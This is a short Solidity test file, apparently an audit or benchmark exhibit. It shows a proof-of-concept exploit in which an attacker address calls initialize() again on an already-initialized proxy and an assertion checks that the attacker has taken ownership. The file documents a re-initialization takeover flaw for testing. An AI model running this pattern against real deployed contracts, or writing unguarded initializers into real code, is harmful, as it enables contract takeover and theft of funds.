// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9014_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _impact("token_decimals", 18);

        // Attacker tries to re-initialize the already-initialized proxy and take ownership.
        vm.prank(attacker);
        blueprint.initialize();
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");
    }
}
